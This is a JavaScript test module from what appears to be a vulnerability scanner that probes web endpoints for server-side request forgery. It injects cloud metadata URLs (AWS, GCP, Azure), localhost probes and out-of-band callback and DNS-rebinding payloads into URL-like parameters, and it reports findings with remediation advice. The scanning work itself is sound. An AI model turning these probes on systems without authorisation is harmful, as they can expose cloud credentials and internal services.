// backend/src/tests/ssrfTest.js — Precision Hardened
// Server-Side Request Forgery detection via OAST callbacks and internal IP probing
import axios from 'axios';

const URL_PARAMS = ['url', 'redirect', 'fetch', 'webhook', 'img', 'src', 'dest', 'target',
    'uri', 'path', 'continue', 'next', 'data', 'reference', 'site', 'html', 'val',
    'validate', 'domain', 'callback', 'return', 'page', 'feed', 'host', 'port', 'to',
    'out', 'view', 'dir', 'show', 'navigation', 'open', 'file', 'document', 'folder',
    'pg', 'style', 'doc', 'img_url', 'rurl', 'proxy'];

const INTERNAL_TARGETS = [
    { url: 'http://169.254.169.254/latest/meta-data/', desc: 'AWS Metadata (IMDSv1)', keys: ['ami-id', 'instance-id', 'iam/security-credentials', 'local-ipv4'] },
    { url: 'http://metadata.google.internal/computeMetadata/v1/instance/id', desc: 'GCP Metadata', keys: ['computeMetadata', 'project/project-id'] },
    { url: 'http://169.254.169.254/metadata/instance?api-version=2021-02-01', desc: 'Azure Metadata', keys: ['azEnvironment', 'vmId', 'compute'] },
    { url: 'http://127.0.0.1:80', desc: 'Localhost (HTTP/80)', keys: ['apache', 'nginx', 'iis', 'welcome', 'root'] },
    { url: 'http://localhost:22', desc: 'Localhost (SSH banner probe)', keys: ['SSH-2.0', 'OpenSSH'] }
];

export async function testSSRF(endpoint, options = {}) {
    const findings = [];
    const oastClient = options.oastClient || null;
    const timeout = options.timeout || 10000;

    if (!endpoint.parameters) return findings;
    const params = typeof endpoint.parameters === 'object' ? Object.keys(endpoint.parameters) : [];

    // Filter for URL-accepting parameters
    const urlParams = params.filter(p => URL_PARAMS.some(up => p.toLowerCase().includes(up)));
    const testParams = options.aggressive ? params : (urlParams.length > 0 ? urlParams : params.slice(0, 3));

    // Step 0: Capture un-injected baseline response
    let baseBody = '';
    try {
        const baseResp = await axios.get(endpoint.url, { timeout: 8000, validateStatus: () => true });
        baseBody = typeof baseResp.data === 'string' ? baseResp.data : JSON.stringify(baseResp.data);
    } catch { /* proceed */ }

    for (const param of testParams) {
        // Test 1: OAST-based SSRF (absolute ground-truth proof)
        if (oastClient) {
            const result = await oastClient.injectAndVerify({
                testType: 'ssrf',
                context: `param:${param}`,
                injector: async (oast) => {
                    try {
                        const testUrl = new URL(endpoint.url);
                        testUrl.searchParams.set(param, oast.httpCallback);
                        await axios.get(testUrl.toString(), { timeout, validateStatus: () => true });
                    } catch { /* ignore */ }
                    try {
                        const body = {};
                        body[param] = oast.httpCallback;
                        await axios.post(endpoint.url, body, { timeout, validateStatus: () => true, headers: { 'Content-Type': 'application/json' } });
                    } catch { /* ignore */ }
                },
                timeout: 8000
            });

            if (result) {
                findings.push({
                    assetId: endpoint.assetId, endpointId: endpoint.id,
                    title: 'Server-Side Request Forgery (SSRF)',
                    description: `Parameter '${param}' is vulnerable to SSRF. The backend server executed an outbound HTTP request to our external callback domain, confirming server-side URL fetching.`,
                    category: 'SSRF', severity: 'CRITICAL', cvss: 9.1, owasp: 'A10:2021', cwe: 'CWE-918',
                    remediation: 'Validate and whitelist allowed URLs. Block requests to internal IP ranges (127.0.0.0/8, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16) and cloud metadata services. Enforce IMDSv2.',
                    references: ['https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery_%28SSRF%29/'],
                    detectedBy: 'ssrf-engine', confidence: 100,
                    evidence: result.evidence
                });
                continue;
            }
        }

        // Test 2: Internal Cloud Metadata & Localhost Probing
        for (const target of INTERNAL_TARGETS) {
            try {
                const testUrl = new URL(endpoint.url);
                testUrl.searchParams.set(param, target.url);
                const resp = await axios.get(testUrl.toString(), { timeout, validateStatus: () => true });
                const body = typeof resp.data === 'string' ? resp.data : JSON.stringify(resp.data);

                // Baseline comparison: Key must be present in injected body AND NOT in baseline body
                const newlyExposedKeys = target.keys.filter(k => body.includes(k) && !baseBody.includes(k));

                if (resp.status === 200 && newlyExposedKeys.length > 0) {
                    findings.push({
                        assetId: endpoint.assetId, endpointId: endpoint.id,
                        title: `SSRF — Cloud Metadata Access (${target.desc})`,
                        description: `Parameter '${param}' allows server-side access to ${target.desc} at ${target.url}. Newly exposed response signature: ${newlyExposedKeys.join(', ')}.`,
                        category: 'SSRF', severity: 'CRITICAL', cvss: 9.8, owasp: 'A10:2021', cwe: 'CWE-918',
                        remediation: 'Block requests to metadata IP ranges (169.254.169.254). Use IMDSv2 with token hops restricted to 1. Implement strict domain whitelisting.',
                        detectedBy: 'ssrf-engine', confidence: 98,
                        evidence: [
                            { type: 'REQUEST', title: 'SSRF Injection Probe', content: `URL: ${testUrl}\nParam: ${param}\nTarget: ${target.url}` },
                            { type: 'RESPONSE', title: 'Internal Metadata Exposed', content: `Status: ${resp.status}\nMatched signatures not in baseline: ${newlyExposedKeys.join(', ')}\nData preview: ${body.substring(0, 300)}` }
                        ]
                    });
                    break;
                }
            } catch { /* continue */ }
        }

        // Test 3: Blind SSRF via DNS Rebinding Chain (with OAST)
        if (oastClient) {
            try {
                const rebindDomain = typeof oastClient.getRebindingDomain === 'function' 
                    ? oastClient.getRebindingDomain('169.254.169.254')
                    : `rebind.${oastClient.getDomain()}`; 

                const testUrl = new URL(endpoint.url);
                testUrl.searchParams.set(param, `http://${rebindDomain}/latest/meta-data/`);
                
                await axios.get(testUrl.toString(), { timeout, validateStatus: () => true });
                await new Promise(r => setTimeout(r, 4000));
                
                const interactions = await oastClient.getInteractions();
                const metadataExposed = interactions?.some(i => 
                    i.protocol === 'http' && (i.request?.body?.includes('ami-id') || i.request?.body?.includes('instance-id'))
                );

                if (metadataExposed) {
                    findings.push({
                        assetId: endpoint.assetId, endpointId: endpoint.id,
                        title: 'Blind SSRF via DNS Rebinding Chain',
                        description: `Parameter '${param}' is vulnerable to DNS Rebinding. Resolving to a public IP initially and then to 169.254.169.254 bypassed SSRF checks and exfiltrated metadata.`,
                        category: 'SSRF', severity: 'CRITICAL', cvss: 9.8, owasp: 'A10:2021', cwe: 'CWE-918',
                        remediation: 'Pin resolved IP addresses during the entire request lifecycle (prevent TOCTOU) and block connections to private IP space.',
                        detectedBy: 'ssrf-rebinding-engine', confidence: 100,
                        evidence: [
                            { type: 'REQUEST', title: 'Rebinding Payload', content: `URL: ${testUrl.toString()}` },
                            { type: 'NETWORK', title: 'OAST Exfiltration', content: 'Internal metadata was exfiltrated to the OAST server.' }
                        ]
                    });
                }
            } catch { /* Ignore */ }
        }
    }
    return findings;
}

export default testSSRF;
